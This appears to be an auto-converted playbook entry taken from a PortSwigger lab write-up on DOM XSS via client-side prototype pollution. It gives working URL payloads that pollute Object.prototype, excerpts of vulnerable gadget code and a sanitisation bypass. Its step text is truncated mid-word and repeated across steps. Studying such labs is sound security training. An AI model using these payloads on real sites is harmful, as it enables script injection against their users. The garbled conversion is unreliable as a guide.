---
id: challenge-dom-xss-via-client-side-prototype-pollution-63970a
name: DOM XSS via client-side prototype pollution
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Client-side prototype pollution via flawed sanitization! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆
category: web
triggers: [dom xss via client-side prototype pollution, xss, unknown, dom, client-side, prototype, pollution]
tools: [burpsuite, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-3e0820629bed
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# DOM XSS via client-side prototype pollution

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-3e0820629bed.json` (`TECH-5D2B4D5CB5451B15`)
**Source validation:** `imported`

## When to use

- DOM XSS via client-side prototype pollution
- xss
- Unknown

## Steps

### 1. Find a source that you can use to add arbitrary properties to the global `Object.prototype`

To find a source (Inputs that are under attacker's control), we can do it manually: 1. Try to inject an arbitrary property via the query string, URL fragment, and any web message data. For example: 2. In the browser console, inspect the Object.prototype to see if we have successfully polluted it with our arbitrary property: 3. If the property was not added to the global prototype, try using different techniques, such as switching to dot notation rather than bracket notation, or vice versa: 4. Re

```bash
vulnerable-website.com/?__proto__[foo]=bar
```

### 2. Find a source that you can use to add arbitrary properties to the global `Object.prototype` (command 2)

To find a source (Inputs that are under attacker's control), we can do it manually: 1. Try to inject an arbitrary property via the query string, URL fragment, and any web message data. For example: 2. In the browser console, inspect the Object.prototype to see if we have successfully polluted it with our arbitrary property: 3. If the property was not added to the global prototype, try using different techniques, such as switching to dot notation rather than bracket notation, or vice versa: 4. Re

```bash
Object.prototype.foo
// "bar" indicates that you have successfully polluted the prototype
// undefined indicates that the attack was not successful
```

### 3. Find a source that you can use to add arbitrary properties to the global `Object.prototype` (command 3)

To find a source (Inputs that are under attacker's control), we can do it manually: 1. Try to inject an arbitrary property via the query string, URL fragment, and any web message data. For example: 2. In the browser console, inspect the Object.prototype to see if we have successfully polluted it with our arbitrary property: 3. If the property was not added to the global prototype, try using different techniques, such as switching to dot notation rather than bracket notation, or vice versa: 4. Re

```bash
vulnerable-website.com/?__proto__.foo=bar
```

### 4. Identify a gadget property that allows you to execute arbitrary JavaScript

In the searchLogger.js JavaScript file, we can see there is config object: In here, we see the config object has a property called transport_url, which is to set element attribute's src value. That being said, that transport_url property is to dynamically append JavaScript file to the DOM. Hence, this is a sink (Unsafe function). Also, the transport_url property is NOT defined for the config object. Armed with above information, we can try to control the src attribute of the element via pollutin

```bash
async function searchLogger() {
    let config = {params: deparam(new URL(location).searchParams.toString())};

    if(config.transport_url) {
        let script = document.createElement('script');
        script.src = config.transport_url;
        document.body.appendChild(script);
    }
```

**Expected:** we see the config object has a property called transport_url, which is to set element attribute's src value.

### 5. Combine these to call `alert()`

Now, we can send a request that set the transport_url property to anything: Then, use the browser "Elements" tab to confirm we can controll the src attribute of the element: As you can see, we changed the element's src attribute to bar! Finally, we can craft a payload that exploit the DOM-based XSS via polluting the transport_url property in config object:

```bash
/?__proto__[transport_url]=bar
```

### 6. Combine these to call `alert()` (command 2)

Now, we can send a request that set the transport_url property to anything: Then, use the browser "Elements" tab to confirm we can controll the src attribute of the element: As you can see, we changed the element's src attribute to bar! Finally, we can craft a payload that exploit the DOM-based XSS via polluting the transport_url property in config object:

```bash
/?__proto__[transport_url]=data:,alert(document.domain);//
```

### 7. Identify a gadget property that allows you to execute arbitrary JavaScript

In the searchLoggerConfigurable.js, we see this: The object config's attribute transport_url is being parsed to an element's src attribute! This is the sink (Dangerous function). However, the method Object.defineProperty() has set the attribute transport_url to non-writable, which is not exploitable. Luckly, since we can add an arbitrary value to method Object.defineProperty(), we can still trigger an DOM-based XSS!

```bash
Object.defineProperty(config, 'transport_url', {configurable: false, writable: false});
    if(config.transport_url) {
        let script = document.createElement('script');
        script.src = config.transport_url;
        document.body.appendChild(script);
    }
```

**Expected:** we see this: The object config's attribute transport_url is being parsed to an element's src attribute! This is the sink (Dangerous function).

### 8. Combine these to call `alert()`

Now, we can use the value attribute in descriptor object in method Object.defineProperty() to write an arbitrary src value: Armed with above information, we can craft a payload that'll trigger an DOM-based XSS:

```bash
/?__proto__[value]=data:,alert(document.domain);
```

### 9. Identify a gadget property that allows you to execute arbitrary JavaScript

In the searchLoggerFiltered.js, we see this: This function searchLogger() has an object called config, and it's attribute transport_url is being parsed to an element's src attribute! Armed with above information, we can pollute the transport_url attribute the trigger an DOM-based XSS payload!

```bash
async function searchLogger() {
    let config = {params: deparam(new URL(location).searchParams.toString())};
    if(config.transport_url) {
        let script = document.createElement('script');
        script.src = config.transport_url;
        document.body.appendChild(script);
    }
    if(config.params && config.params.search) {
        await logQuery('/logger', config.params);
    }
}
```

### 10. Combine these to call `alert()`

Payload:

```bash
/?__pro__proto__to__[transport_url]=data:,alert(document.domain);
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
